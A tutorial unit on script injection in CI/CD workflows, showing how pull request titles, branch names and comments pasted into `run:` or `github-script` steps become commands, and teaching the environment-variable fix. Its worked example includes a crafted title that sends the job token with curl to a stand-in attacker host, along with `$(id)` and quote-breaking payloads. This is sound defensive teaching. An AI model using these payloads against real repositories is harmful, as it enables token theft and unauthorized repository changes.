## Script Injection Through Event Fields

### Advance Organizer

**Where you are:** Chapter 7, CI/CD workflows. You are learning to trace how an outsider gets from "I can submit something" to "my commands run inside your pipeline."

**Refresher (Pipeline Tokens and Secrets):** A job can hold an automatic repository token, limited by its permissions block, and any secret passed to a step as an environment variable is readable by the programs that step runs.

**Problem this unit solves:** A workflow can run an outsider's commands even if it never checks out the outsider's code. A crafted pull request title or branch name can be enough.

**Setting used throughout:** GitHub-style workflow files, run on a Linux machine with the Bash shell.

> [!question] Entry Prediction  
> A workflow contains this step:
>
> 
>
```yaml
- run: echo "PR title: ${{ github.event.pull_request.title }}"
```
>
> Someone opens a pull request titled `$(id)`. In a shell, `$(...)` means "run the command inside and put its output here," and `id` prints the current user and group IDs.
>
> What appears in the log: (A) the text `PR title: $(id)`, (B) `PR title:` followed by user and group IDs, or (C) a YAML error?

> [!check]- Answer & Why  
> **B.** The runner first pastes the title into the script, and only then starts the shell. The shell sees `echo "PR title: $(id)"` and cannot tell that `$(id)` came from a stranger. Double quotes do not stop `$(...)` from running. The YAML file is not at fault, because the title is inserted after the file has been read.

### Concrete-to-Abstract Model

#### The grounded case

Text written as `${{ ... }}` is an **expression**: a placeholder that the workflow system fills in. The first new idea is **expression substitution before the shell runs**. For a `run:` step, the runner:

1. Looks up the value of each expression.
2. Pastes that value, character for character, into the script text.
3. Saves the finished script to a file.
4. Starts a shell to execute that file.

Step 2 adds no protection for the shell. It is like "find and replace" in a text editor.

| Stage | What exists |
| --- | --- |
| You wrote | `echo "PR title: ${{ github.event.pull_request.title }}"` |
| Outsider chose | `$(id)` |
| Shell receives | `echo "PR title: $(id)"` |

An illustrative log (IDs will vary):

```text
Run echo "PR title: $(id)"
PR title: uid=1001(runner) gid=1001(runner) groups=1001(runner)
```

#### Back to processes and system calls

The shell is an ordinary process. When it reads `$(id)`, it uses system calls to ask the kernel for a child process that runs the `id` program.

```text
runner process
└─ bash step-script      reads the finished script
   └─ id                 child process created because of the title
```

The kernel checks what this process is **allowed** to do. It has no record of who typed the characters that caused it. A child process also normally receives a copy of its parent's environment variables, so injected commands can read any token or secret placed in that step.

#### Who chooses the value?

The second new idea is the **attacker-controlled event field**. An *event* is what started the workflow, such as a new issue or pull request. Its *fields* are the pieces of information attached to it. A field is attacker-controlled when an outsider chooses its characters.

| Field | Who chooses it | Treat as |
| --- | --- | --- |
| `github.event.pull_request.title` and `.body` | Pull request author | Attacker-controlled |
| `github.head_ref` (source branch name) | Pull request author | Attacker-controlled |
| `github.event.issue.title` and `.body` | Issue author | Attacker-controlled |
| `github.event.comment.body` | Commenter | Attacker-controlled |
| `github.event.head_commit.message` | Commit author | Attacker-controlled if outsiders' commits can reach the branch |
| `github.event.pull_request.number` | The platform (a whole number) | Not free text |

#### The structure

The third new idea is **quoted environment-variable pass-through**: give the value to the step as an environment variable, then refer to that variable inside double quotes.

```mermaid
flowchart TD
    A["Outsider writes a title"] --> B{"Where is the expression?"}
    B -->|"inside run"| C["Value pasted into script text"]
    C --> D["Shell reads value as part of the program"]
    D --> E["Value can become commands"]
    B -->|"inside env"| F["Value stored in an environment variable"]
    F --> G["Script text stays exactly as authored"]
    G --> H["Shell reads the script, then expands the quoted variable"]
    H --> I["Value is one piece of data"]
```

Bash does not go back and treat the *contents* of an expanded variable as new shell syntax. A `$(id)` or `;` stored inside `PR_TITLE` stays as ordinary characters.

**Invariant:** no text an outsider can choose becomes part of the source code that a shell or other language reads.

**Probe that can fail:** read every script field, such as `run:`. Any `${{` found there fails the check. This rule is stricter than necessary, which makes it easy to verify.

### Worked -> Faded Practice + Misconception Repair

#### Worked example

`gh` below is GitHub's command-line tool. It uses the token in `GH_TOKEN` to act on the repository named in `GH_REPO`.

```yaml
name: thank-contributor
on:
  pull_request_target:
    types: [opened]
permissions:
  contents: write
  pull-requests: write
jobs:
  thank:
    runs-on: ubuntu-latest
    steps:
      - name: Comment on the pull request
        env:
          GH_TOKEN: ${{ github.token }}
          GH_REPO: ${{ github.repository }}
        run: |
          gh pr comment ${{ github.event.pull_request.number }} --body "Thanks for: ${{ github.event.pull_request.title }}"
```

**Step 1: Find the authority.** `pull_request_target` runs with base-repository authority, even for a pull request from a fork. *Why first:* this decides what an injection is worth.

**Step 2: Classify each expression** by where it lands and who chooses it.

| Expression | Lands in | Chooser | Injection path? |
| --- | --- | --- | --- |
| `github.token` | `env` | Platform | No |
| `github.repository` | `env` | Repository owner | No |
| `...pull_request.number` | `run` | Platform, a number | Not exploitable here |
| `...pull_request.title` | `run` | **Outsider** | **Yes** |

**Step 3: Trace the attack.** The outsider uses this title:

```text
$(curl -d "$GH_TOKEN" https://attacker.example)
```

The shell receives (for pull request 41):

```bash
gh pr comment 41 --body "Thanks for: $(curl -d "$GH_TOKEN" https://attacker.example)"
```

| Precondition | Action | Gain |
| --- | --- | --- |
| Anyone can open a pull request from a fork | Open one with the crafted title | The privileged workflow starts |
| Title is pasted into `run` | Shell executes `$(curl ...)` | Outsider's command runs on the runner |
| `GH_TOKEN` is in the step's environment | Command sends it out | Token with `contents: write` and `pull-requests: write` |

The token stops working when the job ends, but that does not make this safe. Injected commands run during the job and can use the token immediately, for example to change unprotected branches. No checkout of the contributor's code was needed.

**Step 4: Rewrite.**

```yaml
permissions:
  pull-requests: write
jobs:
  thank:
    runs-on: ubuntu-latest
    steps:
      - name: Comment on the pull request
        env:
          GH_TOKEN: ${{ github.token }}
          GH_REPO: ${{ github.repository }}
          PR_NUMBER: ${{ github.event.pull_request.number }}
          PR_TITLE: ${{ github.event.pull_request.title }}
        run: |
          gh pr comment "$PR_NUMBER" --body "Thanks for: $PR_TITLE"
```

The name and trigger lines are unchanged.

- **Title moved to `env`:** this cuts the injection, because the script text no longer changes with the title.
- **Double quotes around `$PR_TITLE` text:** the value stays inside one argument (one input handed to the program).
- **`contents: write` removed:** commenting does not need it. This limits the damage if another flaw exists, but does not by itself fix injection.

**Step 5: Verify.** The original `run` block contains two `${{` and fails the probe. The rewrite contains none and passes. The title still appears in the comment, but it no longer runs in the shell.

#### Faded practice

> [!question] Complete the fix  
> This step runs under `pull_request_target`:
>
> 
>
```yaml
- name: Make preview folder
  run: |
    echo "Preview for ${{ github.head_ref }}"
    mkdir -p previews/${{ github.head_ref }}
```
>
> Fill in the blanks, and name one branch name that attacks the original.
>
> 
>
```yaml
- name: Make preview folder
  env:
    BRANCH: ________
  run: |
    echo "Preview for ________"
    mkdir -p ________
```

> [!check]- Answer & Why
>
> 
>
```yaml
- name: Make preview folder
  env:
    BRANCH: ${{ github.head_ref }}
  run: |
    echo "Preview for $BRANCH"
    mkdir -p "previews/$BRANCH"
```
>
> An attacking branch name is `feature/$(id)`. Git accepts it: branch names cannot contain spaces, but they can contain `$`, parentheses, quotes, and semicolons.
>
> **Why `env`:** the branch name no longer becomes script text. **Why quotes:** without them, the shell may split a value at spaces or treat characters such as `*` as filename patterns. Git's naming rules block some of those characters in branches, but not in titles, so quote every time.

#### Misconception repair: "Quotes around the expression make it safe"

Quotes written around `${{ ... }}` are in the script **before** the outsider's text is pasted in, so that text can contain a matching quote and close them early.

| Script line | Title `$(id)` | Title `'; id; echo '` | Title `"; id; echo "` |
| --- | --- | --- | --- |
| `echo "T: ${{ ...title }}"` | **Runs `id`** | Prints text | **Runs `id`** |
| `echo 'T: ${{ ...title }}'` | Prints text | **Runs `id`** | Prints text |
| `echo "T: $PR_TITLE"` (value set in `env`) | Prints text | Prints text | Prints text |

For example, the single-quoted line with the second title becomes:

```bash
echo 'T: '; id; echo ''
```

That is three commands. Trying only `$(id)` against the single-quoted form would wrongly suggest it is safe. An outsider who can read your workflow can choose the quote character that fits. Even an innocent title such as `Don't crash` breaks that line with a syntax error.

#### Misconception repair: "Titles and branch names are just harmless metadata"

*Metadata* means descriptive information about something. A title is descriptive to a person, but to a shell it is just characters, and pasted characters can be commands. Both kinds of field have served as entry points in real incidents: a branch name against the Ultralytics project (December 2024) and a pull request title against the Nx project (August 2025).

#### Where the fix stops working

The environment variable protects the value only while nothing turns it back into code.

| Still unsafe | Why |
| --- | --- |
| `echo "${{ env.PR_TITLE }}"` | `${{ }}` pastes the value into the script again. Use `$PR_TITLE`. |
| `eval "$PR_TITLE"` | `eval` tells the shell to run the text as a command. |
| `bash -c "echo $PR_TITLE"` | A second shell reads the value as its program. |

Quoting also does not check meaning. A program may still read a value starting with `-` as an option, and a value used in a file path may point somewhere unintended.

The trigger changes the **gain**, not the mechanism. In a restricted `pull_request` run from a fork, injected commands can still execute, but normally with a read-only token and no repository secrets.

### Exit Check (Production & Transfer)

> [!question] Audit an unfamiliar workflow  
> `actions/github-script` is a reusable action that runs the JavaScript given in `script:`. It can call the repository's API with the job's token.
>
> 
>
```yaml
on:
  issue_comment:
    types: [created]
permissions:
  contents: write
  issues: write
jobs:
  reply:
    runs-on: ubuntu-latest
    steps:
      - name: A
        env:
          COMMENT: ${{ github.event.comment.body }}
        run: echo "Received ${{ env.COMMENT }}"
      - name: B
        run: echo "Issue ${{ github.event.issue.number }}"
      - name: C
        uses: actions/github-script@v8
        with:
          script: |
            console.log('${{ github.event.issue.title }}')
```
>
> 1. Which steps allow injection, and why?
> 2. Trace the path through step C as precondition, action, gain.
> 3. Rewrite the unsafe steps and the permissions.
> 4. Explain why `env` can help even though `${{ }}` still appears in the file.

> [!check]- Answer & Why  
> **1. A and C.**
>
> - A puts the comment in `env`, then pastes it back into the script with `${{ env.COMMENT }}`. A comment of `$(id)` runs.
> - B inserts a platform-assigned number, so an outsider cannot supply shell syntax. It still fails the strict "no `${{` in scripts" probe.
> - C pastes the title into **JavaScript** source. The mechanism is the same even though no shell is reading that text.
>
> **2. Trace for C.**
>
| Precondition | Action | Gain |
| --- | --- | --- |
| Outsider can open an issue and comment | Sets title to `'); console.log('injected` and comments | Workflow starts with base-repository authority |
| Title is pasted into `script` | JavaScript reads `console.log(''); console.log('injected')` | Outsider's code runs (harmless here) |
| Action holds the job token | Replaced code calls the API | Use of `contents: write` and `issues: write` |
>
> **3. Rewrite.** JavaScript reads an environment variable as `process.env.NAME`.
>
> 
>
```yaml
permissions: {}
jobs:
  reply:
    runs-on: ubuntu-latest
    steps:
      - name: A
        env:
          COMMENT: ${{ github.event.comment.body }}
        run: echo "Received $COMMENT"
      - name: B
        env:
          ISSUE_NUMBER: ${{ github.event.issue.number }}
        run: echo "Issue $ISSUE_NUMBER"
      - name: C
        uses: actions/github-script@v8
        env:
          ISSUE_TITLE: ${{ github.event.issue.title }}
        with:
          script: |
            console.log(process.env.ISSUE_TITLE)
```
>
> The trigger stays the same. These steps only print, so they need no token permissions. A version that posts replies would need `issues: write`.
>
> **4. Why it works.** What matters is *where* the substitution lands. In `env`, it fills a variable's value. The script remains fixed text, and the program reads the value while running, as data. The protection is lost if the script pastes it back with `${{ }}` or evaluates it as code.

### Retention Anchors

**Core primitives**

- **Substitution comes first:** `${{ }}` in a script is replaced before the shell or other language reads it.
- **Attacker-controlled field:** ask "who chooses these characters?"
- **Pass-through:** put the value in `env`, then use `"$NAME"` in the shell.

**Causal edge**

Outsider chooses text → text is pasted into a script → it is read as code → it runs with the step's access → token, secrets, or repository are exposed

**Boundary conditions**

- Quotes around `${{ }}` do not fix injection. Quotes around `$NAME` keep the value in one piece.
- `${{ env.NAME }}` inside a script brings the problem back.
- The rule applies to every language that receives script text, including JavaScript.
- No checkout of outsider code is required.
- Narrow permissions reduce the gain. Data pass-through removes this injection path.
